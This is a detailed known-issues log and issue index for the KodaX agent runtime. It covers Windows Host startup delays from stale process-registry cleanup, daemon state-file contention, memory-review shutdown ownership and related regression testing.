- Introduced: observed in v0.7.97-alpha.10 at `ec442c75`; first affected version unknown
- Created: 2026-10-28
- Fixed: first startup recovery in `v0.7.97-alpha.11`; 2026-10-31 recurrence fixed in `v0.7.97-alpha.12` (`16973a93`); bare-resume discovery feedback (`Finding sessions`, no extra startup work) in `v0.7.97-beta.1` (`e18600b79`)

### Original Problem

Two concurrent `kodax -r` launchers in different directories exceeded 30 seconds.
On Windows, the shared Host process began at 22:33:33.074 and logged ready at
22:34:22.291 (Asia/Shanghai), approximately 49.2 seconds later. A subsequent
read-only SDK attachment took 615 ms and its first selected Session read took
16,011 ms. No exception or causal connection to the preceding merge was established.

### Confirmed startup cause and resolution (2026-10-29)

A fresh default-Host startup reproduced 23,360 ms, with approximately 21.7 seconds
between recovery and MCP initialization. Its stale-child sweep retired 160 of
1,352 registered records. The remaining 1,192 records all referenced Runs and
retained incomplete trees. The previous copied-record probe used a live owner
with unknown identity and skipped cleanup; its fast result missed this branch.

Windows cleanup already shared a process snapshot, but still synchronously
started a PowerShell termination helper for every stale tree even when that
snapshot proved the entire retained complete tree had exited. The helper then
invalidated the snapshot, causing another snapshot probe on the next record.
An isolated public-SDK fixture with 220 complete exited trees exceeded the
60-second Host startup deadline before the fix. With the same record shapes,
the fix started in 1,952 ms and reclaimed all 220 records.

Cleanup now uses its existing complete-tree/PID/start-identity proof before
spawning a terminator, reusing the snapshot already read for capture. Live,
incomplete, unreadable and unavailable-snapshot paths retain their termination
or unknown outcomes. Owner checks, Run cleanup requirements and quarantine
rules are unchanged. Bootstrap phase records now include UTC timestamps.

The permanent bundled regression starts two concurrent resume clients with
220 exited records and 400 saved messages. Cold readiness took 2,282 ms;
the first concurrent Session/history reads took 47 ms. A combined run with
existing shared-Host lifecycle regressions took 2,457 ms / 46 ms. Two packaged
`kodax -r` PTYs in different directories restored history and emitted the prompt
in 3,161 ms and 3,497 ms with the same 220-record scenario. Actual default
Host readiness after the fix took 1,896 ms; the two reported Sessions read in
23 ms and 8 ms. The real 160 retired records had already been reclaimed by the
slow baseline, so this last real-home timing is acceptance, not a same-input
before/after comparison. No registry was cleared or user Host force-replaced.

### Startup recurrence: missing identities and reused PIDs (2026-10-31)

The locally rebuilt alpha.11 again timed out before the default Host became
ready. Both bootstrap attempts stopped at the initial managed-child recovery
boundary. The registry contained 3,264 version-4 records, including 2,103 without
the original root start identity. Thirty-two non-Run records with missing root
identity referred to currently live/reused PIDs at the time of inspection.

The previous complete-exited-tree fix remained present. A different branch
still queried each live PID's command line through synchronous PowerShell,
even when the original identity was missing or the shared snapshot could
already reject a reused PID. A native public-SDK probe with eight missing-identity
records took 7,286 ms and eight queries. With the shortcut, the same shape took
3 ms and no queries; 3,264 records took 146 ms. These are isolated measurements,
not a same-input measurement of the user's default Host.

Missing original identities now stay unknown at their original registry paths.
Known mismatched identities use the existing quarantine path and retain their
original bytes. Matching identities and unavailable snapshot identities still
use the original command-line/creation-time confirmation. No termination or
Run-drain authority is inferred from these shortcuts. No timeout was increased.

Those two shortcuts alone still timed out against the real default home.
Further isolation found a third branch: non-Run records with retained incomplete
trees still launched a terminator per tree, even when no retained original
process was alive. The existing incomplete-tree check was only used for Runs.
It now also precedes non-Run historical termination: unverified trees retain
their evidence in quarantine; a known live retained process still goes through
exact cleanup. Explicit Run cleanup and drain authority remain unchanged.
For non-Run records this shortcut requires known absence or identity mismatch,
not merely unavailable snapshot evidence. A regression specifically preserves
exact-handle cleanup when CIM confirms the live root but the snapshot fails.

The strengthened bundled regression adds 512 records covering missing identities,
reused PIDs and incomplete extinct/reused trees. Before the third fix it reproduced
the actual daemon-startup timeout in 12,485 ms. With all three fixes, readiness
took 2,205 ms and restart 1,570 ms, with saved history and every record preserved.
The earlier 220-tree case also passed (2,597 ms ready, 48 ms first history reads,
1,509 ms restart).
Two real-process command-mismatch fixtures now capture the root identity so
they continue to exercise command verification; missing-identity evidence is
covered separately. Real default-home acceptance then took 3,197 ms to ready
and 58 ms to read the reported Session/history. All 2,908 registry records
present before that attempt survived byte-for-byte at their original or
quarantine paths; auth/config bytes were unchanged. Earlier unsuccessful
recovery had already quarantined some of the original 3,264 records normally,
so this is acceptance, not a same-input before/after comparison. No registry
reset or forced owner replacement was used. These measurements precede
main-branch integration.

The runtime fix is now on local Root main. Its actual linked CLI restored the
reported Session and reached the input prompt in 3,470 ms, then exited normally;
auth/config bytes were unchanged. Final source acceptance combines the broad
run with complete-file reruns after correcting test fixtures/environment:
18,783 passed, 98 skipped and 19 todo. This is not a claim that the first broad
invocation passed: it recorded 48 failures in seven files, all covered by the
final Main rerun (1,547 passed, 41 skipped across eight files, including the
real-history parser checks). Built Main acceptance covers 81 unique cases after
an isolated Skill catalog failure passed its one-case and six-case reruns;
that transient failure's cause was not attributed. See the regression guide
for frozen inputs, initial failures, rerun configuration and limits.

Standalone LSP tests also reproduced a separate contributing source of registry
growth: six records were left under a deliberately isolated substitute user
profile when no config-home override was supplied. Global Vitest setup now
assigns each test file a private temporary fallback `KODAX_HOME`, while explicit
overrides remain supported. Nonempty fallback homes retain diagnostic evidence;
they are never recursively cleared as a substitute for verified process cleanup.
Tests that exercise the homedir fallback explicitly unset the environment override.
Review also identified a legacy MCP OAuth test that read and recursively removed
the homedir token directory despite creating an unused temporary fixture. Its
read/write/cleanup paths now all use that fixture. An isolated substitute-profile
sentinel was deleted before this test fix and preserved afterwards; no real
credentials were used in this comparison. The first broad run was interrupted
for this correction and is not acceptance evidence.

### Remaining first-read evidence

The historical 16,011-ms read has not been independently reproduced or causally
attributed. Subsequent direct storage reads were 19–27 ms and existing-Host views
4–7 ms. A separate isolated Host running 16 harmless shell identity commands
completed all Runs; 63 sampled Session reads peaked at 1,444 ms (first: 14 ms).
This shows runtime contention without reproducing the historical 16 seconds.
Do not claim that all first-read latency or post-answer finalization is fixed.
Issue 371 remains Open for that un-attributed observation. See the
[regression guide](test-guides/ISSUE_371_v0.7.97_REGRESSION_GUIDE.md) for the
confirmed reproducer, safety boundaries and remaining scope.

The separate post-answer example is not verifier execution: the persisted last
answer timestamp is 22:38:58.698, `memory_outcome_digest` is 22:39:10.105, and Run
terminal is 22:39:13.749. The substrate awaits memory completion/persistence and
other finalization work; a generic Worker timer does not identify that stage.
The timestamps establish the approximately 15-second finalization interval,
not a breakdown attributing every second to memory or a guarantee that the UI
never retains an older status. Sidecar Verifier retirement remains as specified
in ADR's v0.7.97-alpha.4 addendum.

## Issue 353: Workflow control applied to a terminal run freezes the process projection

- Priority: Medium
- Status: Open
- Introduced: FEATURE_298 unified workflow control plane; observed during the
  v0.7.97-alpha.1 release validation
- Created: 2026-10-08

A workflow whose script completes within milliseconds reaches the terminal
`completed` state before a client's `pause`/`stop` control RPC lands. The
control path records the requested state optimistically: the process
projection reports `paused` with `latestMessage: "workflow paused"` while the
underlying run summary already reads `completed`, and later `resume`/`stop`
controls never move the frozen projection. Observed through
`src/sdk-client.workflow.test.ts` when two sequential dual-client cases race
the run's completion: the fixture script previously used `setTimeout`, which
does not exist in the restricted script realm, so every run failed before the
race could surface; making the fixture compliant exposed the projection
freeze. Control operations should decline terminal runs (the manager already
returns `false`) without mutating the process projection. Tracked release
validation applies controls only to a live run; the underlying decline
without projection mutation remains open.

## rc.9 follow-up — text tools reject a workspace root containing native state

Fixed in local source on 2026-09-22; first published in `0.7.96-rc.10`.
Edits-mode `edit` and `write` could fail with `Runtime write policy targets
protected native text state: <user home>` even for ordinary project files.
The same root configuration also affects Auto and Full Access.

The trusted text host passed every authorized workspace root to native artifact
loading as an untrusted write grant. A home root contains the protected native
cache, so the loader rejected the entire operation before accessing its target.
Snapshot and commit now use the authorized canonical target for cache protection:
a trusted text transaction can mutate that file, whereas a shell grant exposes
a subtree. Development artifact sources still check every authorized write root
so a writable manifest cannot redefine trusted native bytes; production artifacts
remain pinned by the embedded manifest. Review caught and corrected an initial
patch that also narrowed the development-source check. Target authorization,
protected native state/alias rejection, and shell policy checks remain in place.

Source-mode self-hosting remains restricted: `npm run dev` while authorizing the
KodaX installation itself as a writable workspace rejects the mutable native
manifest/artifacts (`native artifact source overlaps a writable Runtime root`).
Confirmed again on 2026-09-27, unchanged from main, in Session
`20260927_200619_obcfd6345fd92c`. Use a bundle with an embedded manifest for this
workspace. After rebuilding and finishing all work on the old source Host, stop
that Host normally and launch `node scripts/kodax-bin.cjs`; source and bundle
entries have different build origins. An isolated bundled Product Client/daemon
successfully wrote and edited a scratch file with this repository as projectRoot.
The existing cold-load test rejects development artifacts, while all three
pinned text-tool modes (Edits/Auto/Full Access) pass. Do not remove the source trust
check or treat `NODE_ENV=production` as an embedded artifact manifest.

Regression tests in `src/windows-text-transaction.test.ts` exercise actual
write/edit transactions in Edits, Auto, and Full Access, broad ancestor roots,
and protected targets/aliases at both snapshot and commit. Cold-loading tests
reject writable development sources and allow digest-pinned production artifacts
with home/installation roots authorized. All three mode cases reproduced the
original error before the fix. Windows validation passes;
the portable cases still require native Linux/macOS execution on those runners.
Manual steps are in `docs/test-guides/FEATURE_295_v0.7.96_TEST_GUIDE.md`.

Additional Windows regression checks cover Bash and sandbox lifecycle/routing,
same-revision CAS and stale-write preservation. Four real sandbox cases pass:
restricted target startup, replacing sandbox-created files with text tools,
cross-policy write isolation, and simultaneous background Bash, second-Runtime
Bash, and text writes. The protocol-5 native binding smoke also passes its
cross-process CAS race (one writer succeeds, one receives stale). An initial
direct smoke invocation found an old protocol-4 addon in the development node
directory; verification used the hash-checked protocol-5 artifact in `dist/native`
as the repository's native test runner does. No native binary was replaced.

## rc.9 follow-up — MCP cancellation fixture and managed maintenance ownership

These follow-up changes are first published in `0.7.96-rc.10`.
They do not publish a package or change the Space Registry dependency.

The MCP image-validation cancellation regression used the default one-second
`vi.waitFor` to wait for validation. A legal 1.2-second initialization delay
reproduced failure before cancellation was actually exercised. Teardown then
interrupted initialization and caused a secondary framing/fixture-server error
and an unhandled rejection. The test now waits for the validation-entry event,
observes early operation failure, and always aborts/releases/settles pending work.
It covers immediate and delayed initialization. Production startup/request
timeouts, MCP behavior and validation are unchanged. The MCP/image-history batch
passes 18/18 with no unhandled errors. Evidence is retained under
`%TEMP%/kodax-mcp-cancel-diagnosis-mlmiyv4c`.

A separate Windows Stop cleanup investigation established that asynchronous
managed terminal repo-intelligence/artifact maintenance can still hold the test
workspace after `Runtime.close()` returns. A natural observation found an owned
Git process during cleanup; a four-second delay applied only to that real
maintenance Git invocation reproduced the original `EBUSY` test on both rc.9
and checkpoint `0ec6aa41`. It preserved the real cwd, output and original Git
timeout rather than mocking deletion failure. The six historical failures have
no original PID trace, so this does not establish every individual cause.

The minimal repair registers the whole optional maintenance factory with its
own Runtime before it can start. Run completion, successor admission and Stop
remain independent of it. Close stops accepting new optional maintenance and
waits for existing owned work before releasing Actor/executor/owner-liveness
resources. It does not cancel shared repo caches or serialize other Runtimes.
The public-Runtime gate was observed RED before the repair. Four new cases cover
nonblocking Run/successor completion, instance isolation, concurrent/idempotent
close, late scheduling and failed projection cleanup. The original real slow-Git
feedback now passes with zero tracked children at directory cleanup. A slow
maintenance operation may extend **Runtime close**, not normal Run or Stop.
Evidence: `%TEMP%/kodax-stop-ebusy-analysis-20260922-152607/FINDINGS.txt` and its
adjacent RED/GREEN logs. The discarded initial observer is explicitly invalid:
it failed to preserve `execFile`'s custom promisify contract; corrected evidence
uses the self-checked v3 observer.

Final verification: the complete Runtime test file and four new maintenance
cases pass 348/348, with no failures or skips. Five focused files pass 156/156,
including all Stop-admission cases, Shell recovery, daemon host and managed
runner regressions; these batches overlap and must not be summed. Source/test
type checks, package builds and the distribution bundle build pass. A separate
rebuilt-distribution acceptance case uses the public Runtime, offline Provider
and a real Shell command: command Exit 0, completed Run, confirmed Stop, close
waiting for the held artifact, shared concurrent close promise, and successful
temporary-root cleanup. Both independent review axes have zero remaining
findings after test failure-cleanup corrections. No complete 15,000+ SDK suite
was rerun in this follow-up; the original unexplained observations remain open.

### Source repair: independent memory-review shutdown ownership

During the lifecycle regression setup, the normal root-agent path also produced
an `ENOTEMPTY` cleanup failure under `memory-review-inbox/.../.branch-authority.lock.queue`.
The separate background review chains in `runner-driven` and `run-substrate`
were not covered by the managed repo/artifact tracker. `memory-runtime` stored
only a module-global latest drain, while Runtime close did not own those chains.
The earlier isolated maintenance gate used the existing
child-agent context to exclude this independent path; the real slow-Git feedback
retains the original root context and passed in that sample. Neither result
claims that all memory-related cleanup races have been eliminated.

The dedicated 2026-09-22 follow-up reproduced the public Runtime defect:
close returned while the actual review callback's signal was still unaborted.
Runtime now registers its own short memory setup/finalization IO and background
drains before execution; closing refuses new work, cancels review requests and
awaits already-started work before releasing the owner. It does not await the
global latest drain or another Runtime's work. Run/Stop/successor behavior stays
independent of background review.

A completion-callback regression also exposed foreground memory persistence
after close. Managed execution now finishes its already-required durable memory
finalization before publishing completion. The outer finalizer remains
idempotent. Close during an unfinished/cancelled Run may decline memory work
that has not started; a completed Run's digest/job is durable before observers
can close the Runtime. No whole-provider-lifetime wait is added.

Real filesystem gates additionally reproduced close during branch-authority
setup and managed curator-report persistence. A process observer identified the
subsequent `getGitContext` Git child holding the workspace after close. Setup
now checks cancellation before continuing to prompt/Git work; already-started
memory IO remains owned. These tests remove their exact temporary directory
immediately after close, without retries or delayed cleanup.
The classic finalizer also owns learned-Skill outcome and binding-release IO,
including when no memory session exists. A real project-canary binding write
reproduced premature close and passes after this correction.

Runtime-close cancellation returns decisions to pending with frozen input and no claim, without
consuming provider attempts. Started effects finish and record action receipts;
resumption skips completed carriers. Legacy successful reviews finish their
receipt even if cancellation arrives afterwards, while cancellation before any
effect (including while waiting for its lock) remains retryable. Actual storage
failures retain their failure/attempt diagnostics rather than being disguised
as cancellation.

The optional reviewer signal is backward compatible with single-argument
reviewers. Owned work waits for real settlement: custom callbacks that ignore
cancellation, or an already-started filesystem operation, cannot be forcibly
terminated by a Promise timeout. Unowned callers retain the old hard-timeout
behavior. The default production reviewer already propagates cancellation to
the HTTP provider. Worker shutdown budgets, generic file-lock protocols,
Shell/sandbox behavior and provider retry policies are unchanged.

Credential scope remains an explicit boundary: a terminal review cannot reuse
a settled Run's revoked scoped credential authority. The job stays pending for
a later authorized Run. Cancellation by revoking an active Run's credential
scope follows the existing provider-failure/backoff path; it is distinct from
Runtime-close cancellation of an owned review. This follow-up does not extend
credential lifetimes or change credential fallback. Built tests distinguish
ambient terminal review from scoped startup review followed by Stop and quit.

Validation: the memory/control/coding batch passes 174/174; public Runtime
memory/maintenance/Stop gates pass 29/29 (12 new memory cases); Runtime/managed
and classic integration passes 472 with two pre-existing TODOs; final classic
and learned-Skill checks pass 32/32; Shell cleanup checks pass 7/7. These batches
overlap and are not additive. Full build, source and test type checks pass.
The eight existing built acceptance files pass 36/36. Build validation used the
shared workspace, which also contains an independent Windows native-text repair;
that repair is not part of this memory change. The full SDK suite was not rerun.
The three new real-HTTP built cases pass 3/3: Worker close 136ms within the
unchanged two-second budget, ambient daemon close/owner verification 436ms, and
scoped Stop/quit followed by recovery after its real retry deadline. Both daemon
cases confirm process/Windows Job exit and released ownership. All three recover
exactly one receipt and clean their own temporary directory. Final evidence:
`%TEMP%/kodax-bundle-memory-final-f838dfe5154d4859b37b78c52404da3c.log`.

Review — Standards: earlier fixture-failure cleanup findings were corrected;
no remaining finding in that review. Spec: foreground ownership, completion
ordering and cancellation-before-effect findings were corrected and the scoped
credential distinction was clarified. The final Spec recheck found no new
production gap. A follow-up review correction settled a caller signal already
aborted at entry as an interrupt terminal at the post-setup gate instead of a
raw rejection, keeping the CAP-005-001b and CAP-086-003 contracts (defined
`KodaXResult`, terminal `onComplete`, no escaped exception) while preserving
cancellation-before-prompt/Git work.

This repair is first published in `0.7.96-rc.10`. Reproduction and
acceptance details are in
`docs/test-guides/FEATURE_289_v0.7.85_TEST_GUIDE.md`; evidence is retained under
`%TEMP%/kodax-memory-exit-20260922-171632` and
`%TEMP%/kodax-memory-close-followup-20260922`.
Customer PowerShell/CIM capability failure remains a separate unconfirmed issue.

## Source-only diagnostic follow-up — Windows Runtime identity probes

The investigation below records the diagnostic checkpoint `0ec6aa41`, including
the original failed Electron gate. The subsequent source repair is tracked as
[Issue 338](#issue-338-windows-daemon-state-replacement-fails-under-concurrent-json-readers).
Its complete packaged Electron run now passes, including restart. Original
failures remain documented as historical evidence; the customer-specific
PowerShell/CIM cause is still not established by this state-file repair.

The 2026-09-21 customer investigation found that a generic Windows exit-evidence
error cannot distinguish failed boot identity, process identity, and Job metadata.
The original missing daemon capability can also be obscured by a later safe-exit
failure. The customer-specific PowerShell/CIM cause remains unconfirmed.

This working change adds structured diagnostics only. Existing probes, arguments,
timeouts, positive/negative caches, ownership checks, credentials and compaction
behavior remain unchanged. It does not remove PowerShell dependencies or claim to
fix the customer's Windows lifecycle failure. No version bump or publication is
included. Space dependency updates must use a separately reviewed SDK artifact.

The existing daemon log now captures the synchronous owner probes that occur
before the daemon host installs its persistent sink. The temporary sink restores
the previous registration in `finally`; diagnostic write failures cannot change
the probe result. Payloads contain bounded status fields, not subprocess output,
environment, credential or owner identity values. See the embedder guide's
Runtime exit section for the existing public diagnostic sink and event stages.

Validation: each new diagnostic seam was observed RED before implementation.
Focused Windows/settlement/upgrade/diagnostic tests passed (155, 3 platform skips),
followed by host/manager/probe regressions (66), history/credential/compaction/exit
regressions (58), and sandbox regressions (93, 40 platform skips). These batches
overlap and are not an aggregate full-suite count. Source/test type checks and
package, bundle and declaration builds passed. Built-SDK credential and daemon
manual/managed compaction tests passed (15). Tests use synthetic credentials and
isolated temporary state; customer credential material was not accessed.

The follow-up end-to-end gate on 2026-09-21 rebuilt the SDK and passed both
source and test type checks. All four real Windows launcher handoff cases
passed, including launcher death and cancellation before publication. The
24 real cross-process CLI cases passed, as did 36 built-artifact tests covering
provider credentials, manual/managed compaction, text recovery, image validation
and native packaging. A separate serial source regression run passed 680 tests
across 22 files (one platform skip), including all 344 SDK Runtime cases.

The Electron smoke first exposed a pre-existing artifact-check error: the
installer's nested ASRT path differs from electron-builder's hoisted layout.
The guard now resolves ASRT using the packaged Electron executable from inside
the SDK's ASAR location, rejects resolution outside that archive, and retains
all physical native-file checks. Five regression cases pass, including rejecting
an existing but incorrectly resolved copy. The next attempt stopped before
Runtime startup because this host's NUL-device account ACE was missing or
duplicated. The unchanged native verifier reproduced that failure. Standard
`kodax sandbox setup` restored readiness in place; both account SIDs remained
unchanged and the native NUL verifier then returned zero. Setup recalculated its
existing read scopes and refreshed the generation using its normal policy; no
product checks were bypassed.

The restored-host Electron run passed 20 sandboxed commands, four concurrent
sessions, independent-process sandbox sharing, environment isolation, GUI
detach with daemon survival, and the first exact-owner shutdown. It then failed
on restart: replacing `daemon.json` from `starting` to `ready` returned `EPERM`
and the new daemon exited before becoming healthy. The first state write had
succeeded approximately 10 ms earlier. The state writer and startup transition
are unchanged from HEAD; this observation alone does not rule out a timing
regression. A later 100-replacement probe of independent files in the same
directory passed, so that probe did not reproduce a persistent directory write
failure. The competing handle or other cause of the original failure remains
unknown. No retry, timeout increase or lifecycle behavior change was added.

The end-to-end acceptance gate is therefore **not passed**; commit and push were
withheld under the owner's conditional instruction. Retained evidence is under
`%TEMP%/kodax-electron-daemon-smoke-j1CxUv/` (`result.json`,
`restart-result.json`, and the profile's `bootstrap.log`/`daemon.log`), with the
runner output in `%TEMP%/kodax-diag-electron-e2e-restored.log`. A next investigation
should compare unchanged-HEAD and candidate packaged restarts under the same
host state and capture Windows file-operation/handle evidence at the failing
replace, keeping original startup deadlines and ownership checks intact.

Follow-up analysis reproduced the same `EPERM` using the unchanged HEAD writer
and a separate process doing ordinary `readFileSync` calls. Both HEAD and the
candidate fail under a continuous reader with Node 22 and Electron 42 writers.
With a 100 ms reader interval, both Electron writers fail near the first read;
both Node writers complete 1,000 replacements. This deliberately aligned startup
phase is not a steady-state failure-rate measurement. After each reader exits,
the same file accepts 200 replacements. The extraction hashes match HEAD and
candidate, and the natural-reader experiments do not inject ACL changes or
special sharing flags. Failure-time native sampling was delayed by 38–60 ms,
so it does not identify the original competing handle or its instantaneous
Win32 error. Separate controlled ACL and sharing experiments produce the same
Node `EPERM`; the error code alone is not sufficient evidence of either cause.

The retained candidate package subsequently passed a reduced restart replay
and a 20-command/four-session replay. An isolated build of exact HEAD `6b71837`
also passed the 20-command/four-session replay using the same Electron fixture,
dependencies and native binaries. These replays preserve lifecycle assertions
and deadlines but skip repackaging and independent-process sandbox warmup; they
do not erase the original failed gate. Evidence and frozen scripts are in
`%TEMP%/kodax-state-rename-probe-20260921-211832/` and
`%TEMP%/kodax-eperm-investigation-q3eWnz/replay-results.json`; baseline package
provenance is in `%TEMP%/kodax-sdk-head-6b71837-ccb2b9c0/provenance.json`.
This establishes an existing Windows state-replacement contention weakness,
not a new credential or compaction defect. No product fix has been applied;
a bounded Windows-only retry of the same atomic rename is being evaluated
separately from the approved diagnostic-only patch.

A temporary writer-only prototype subsequently completed 1,000 contended
replacements in each HEAD/candidate × Node/Electron combination. Readers saw
no malformed JSON or read errors. Simulated permanent EPERM still propagated
the original error, preserved the previous state and cleaned temporary files.
Its 200 ms retry budget took 206.8–215.3 ms in permanent-failure controls due to
scheduling, so it is not a strict wall-clock bound. This is feasibility evidence,
not an implemented fix or complete lifecycle validation. Detailed analysis and
artifact references are retained in
`%TEMP%/kodax-eperm-investigation-q3eWnz/ANALYSIS.md`.

The owner subsequently requested a separate checkpoint commit on the `KodaX`
branch before implementing the bounded state-replacement repair. This checkpoint
records the diagnostic changes and the unresolved contention evidence; it does
not declare the original Electron acceptance gate passed or publish an SDK.

## Main-branch fix — Windows unpublished daemon cleanup (Issue 337)

Main independently reproduced a Windows launcher dying before service publication
and leaving its detached Node wrapper, PowerShell Job owner and daemon alive.
This differs from the historical parity-test residue, whose fixture scripts live
only on the next-version development branch.

The isolated runtime fix arbitrates publication against launcher loss once. An
unpublished candidate is reclaimed; an already published shared service survives
the launcher's death or cancellation so another client's work can finish. It adds
no new process, recurring timer or work to existing-owner reuse. Main's standalone
A2A serving and client architecture remain unchanged.

The original reproduction, 76 focused tests and four built CLI/SDK acceptance
cases pass. Ten alternating performance pairs measured a 54.53 ms cold-median
increase, accepted by the owner as distinct from prior second-scale regressions;
warm reuse did not slow down. Corrected full-suite validation completed with
15,843 passing tests, eight failures and two unhandled errors. The unchanged main
baseline has ten failures and two unhandled errors, reproducing seven candidate
cases and the reporting error. Follow-up probes reproduced the worktree deadline
on unchanged main: a simulated child still performed real synchronous OS identity
queries. Consistent fixture isolation removes those queries, preserves the
original deadline, and adds registration-before-execution/failure contracts.
All 40 worktree tests and 20 real registration tests pass, without a runtime code
change. Corrected full-suite verification has 15,845 passes, nine failures and one
MCP unhandled error; worktree passes and the report timeout no longer occurs.
A parallel SDK child exit before health remains unexplained because its original
log was deleted by fixture cleanup. The authorized follow-up preserved startup
logs and passed 40 four-worker Space repetitions on each version, the SDK's first
33 cases under mixed CLI/Stop/Bash load on each version, and four no-disk-cache
starts on each version. A further complete candidate run passed all 344 SDK
cases: 15,845 total passes, nine failures and two unhandled errors. Worktree 40/40
and Windows supervisor 20/20 also passed. Remaining failures include known Stop
`EBUSY`/MCP issues and CLI timing/start/stop observations whose causes are not all
established. A separate baseline fault injection demonstrates the A2A test timing
vulnerability, not the cause of every CLI failure. No production source changed
during that diagnostic follow-up. On 2026-09-21 the owner explicitly requested
landing the existing fix on `KodaX` and synchronizing it into the 0.7.97 development
branch. The unexplained observations remain open; this integration decision is
not a claim that the complete test suite passed. The final development-to-main
fast-forward remains a later owner action.
See the
[main-branch regression evidence](test-guides/ISSUE_337_v0.7.96_REGRESSION_GUIDE.md#main-branch-backport-and-integration-evidence).

## Open — Restart long-running REPL processes after KodaX updates (2026-09-10)

A running process does not reload code merely because files were rebuilt.
The product REPL keeps its UI/client code in memory; Provider execution and
serialization belong to the Host. Embedded SDK execution keeps both in its
own process. Restart an old REPL or embedded SDK process after updating its
code. The product launcher checks Host build identity and can replace an
eligible idle Host normally; active work blocks replacement instead of being
force-stopped. A passive SDK connection does not perform this upgrade.

## Issue Index
<!-- Quick reference table for all issues -->

| ID | Priority | Status | Title | Introduced | Fixed | Created | Resolved |
|----|----------|--------|-------|------------|-------|---------|----------|
| 496 | Medium | Resolved | `ask_user_question` options without a `label` string rendered as `[object Object]` | Object options of `ask_user_question` | `v0.8.0-alpha.2` (`da5cc4ee9`) | 2026-12-18 | 2026-12-18 |
| 495 | Medium | Resolved | A provider answer cut off at its output limit lost text or ended as complete | CAP-074 max-tokens continuation and the Runner adapter's continuation ladder | `v0.8.0-alpha.2` (`d3c930a7d`) | 2026-12-18 | 2026-12-18 |
| 494 | Low | Open | A trusted text commit that begins while another replaces its target fails to canonicalize the path | Trusted text transaction host; met by Release dispatch `49997979228` | - | 2026-12-17 | - |
| 493 | Low | Open | A search whose root path check fails reports `No matches` with no marker | Fail-closed root check of the readable-path guard; met by Release dispatch `49980247163` | - | 2026-12-17 | - |
| 492 | Medium | Open | The macOS setup guide still sends Intel Mac users to `brew install ripgrep` | Homebrew's September 2026 end of Intel macOS bottles | - | 2026-12-17 | - |
| 491 | High | Resolved | The darwin-x64 jobs could not install ripgrep after Homebrew ended Intel macOS bottles | Homebrew's September 2026 end of Intel macOS bottles | `v0.8.0-alpha.1` (`817337633`) | 2026-12-17 | 2026-12-17 |
| 490 | High | Resolved | The packaged Electron daemon gate still called the retired protocol v1 shapes | v2 client migration of the gate (`e71203f95`) | `v0.8.0-alpha.1` (`8f6946649`) | 2026-12-17 | 2026-12-17 |
| 489 | Low | Resolved | A `--git-dir` target with backslashes was not resolved on Windows | git read-safety check | `v0.8.0-alpha.1` (`9db5a5b6b`) | 2026-12-16 | 2026-12-16 |
| 488 | High | Resolved | A queued input with a private lease skipped the Session policy recheck at delivery | `FEATURE_344` private-lease admission (unreleased) | `v0.8.0-alpha.1` (`47902bfb5`, `d9deef7fe`) | 2026-12-16 | 2026-12-16 |
| 487 | Medium | Resolved | The Script cell deadline counted worker startup | Script cell deadline | `v0.8.0-alpha.1` (`c476519d2`) | 2026-12-16 | 2026-12-16 |
| 486 | Medium | Resolved | A Run was published before its admission was durable | Host protocol v2 run admission | `v0.8.0-alpha.1` (`c476519d2`, `b27940968`) | 2026-12-16 | 2026-12-16 |
| 485 | Medium | Resolved | A daemon start reported a pre-v2 Host as an identity mismatch | `FEATURE_314` v2-only launcher (unreleased) | `v0.8.0-alpha.1` (`c476519d2`) | 2026-12-16 | 2026-12-16 |
| 484 | High | Resolved | A sandboxed command could write note memory | `b8e16314f` (FEATURE_308 note stores) | `v0.8.0-alpha.1` (`d639be3d7`) | 2026-12-17 | 2026-12-17 |
| 483 | High | Resolved | Host Session turns still trigger redundant full-file rewrites and large cache manifest writes | `b13efc9d3` (Stage 1 end-to-end audit) | `v0.8.0-alpha.1` (`378487857`) | 2026-12-14 | 2026-12-16 |
| 482 | Medium | Resolved | Automatic compaction sends its summary instruction only through the ephemeral suffix | shared-prefix compaction request | `v0.8.0-alpha.1` | 2026-12-09 | 2026-12-16 |
| 481 | Medium | Resolved | A tool outside the built-in list never resets the loop circuit breaker (Open on `v0.7.97`) | `792bf1483` | `v0.8.0` (`FEATURE_332`) | 2026-12-07 | 2026-12-06 |
| 480 | Medium | Resolved | A tripped loop circuit breaker ends the Run with no reason a client can show (Open on `v0.7.97`) | `792bf1483` | `v0.8.0` (`FEATURE_331`) | 2026-12-07 | 2026-12-05 |
| 479 | Medium | Resolved | A Windows profile moved with a junction fails native helper provisioning as an unsupported path | native artifact store V3 | `v0.7.97-rc.11` | 2026-12-06 | 2026-12-06 |
| 478 | Medium | Resolved | The Windows sandbox helper has no version information or application manifest | `kodax-windows-sandbox.exe` | `v0.7.97-rc.11` | 2026-12-06 | 2026-12-06 |
| 477 | High | Resolved | A Windows native helper failure is a retryable "unavailable" message that lists every folder searched | native artifact store V3 | `v0.7.97-rc.11` | 2026-12-06 | 2026-12-06 |
| 476 | High | Resolved | Windows Host startup fails when it cannot copy its own helpers into %LOCALAPPDATA% | native artifact store V3 (`host-only` tier) | `v0.7.97-rc.11` | 2026-12-06 | 2026-12-06 |
| 475 | Medium | Resolved | Repeated observe calls between actions read as a stall | `713447a48` (stall detector) | unreleased (`KodaX-next-dev`) | 2026-12-06 | 2026-12-06 |
| 474 | Medium | Resolved | The stall sidecar sees no text from a tool result that has an image | `9a982fbfe` (stall sidecar middleware) | unreleased (`KodaX-next-dev`) | 2026-12-06 | 2026-12-06 |
| 473 | Medium | Resolved | The auto reviewer does not know a host-lent tool | `d5ea77884` (host tools as run-scoped tools) | unreleased (`KodaX-next-dev`) | 2026-12-06 | 2026-12-06 |
| 470 | Medium | Resolved | Child agents of a hosted tenant use the machine's note store | `4cd78c1da` (one note store across child agents) | unreleased (`KodaX-next-dev`) | 2026-12-04 | 2026-12-04 |
| 469 | Medium | Resolved | The Auto reviewer model in config.json never reaches the Host | `5f48c380d` (REPL reads Session settings from the Host) | `v0.7.97-rc.10` | 2026-12-03 | 2026-12-03 |
| 468 | Low | Resolved | A Script executor that cannot run is an internal failure on v2 | `a349eabb9` (work modes) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 467 | Medium | Resolved | A provider refusal of a compaction on a lent key is an internal failure | `9587ab29e` (credential leases) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 466 | Low | Resolved | An input image no codec can read is an internal failure on v2 | `58bca775a` (durable visual recall) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 465 | Low | Resolved | A CLI launch makes the Host write startup progress nobody watches | `3c00658c4` (Host library) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
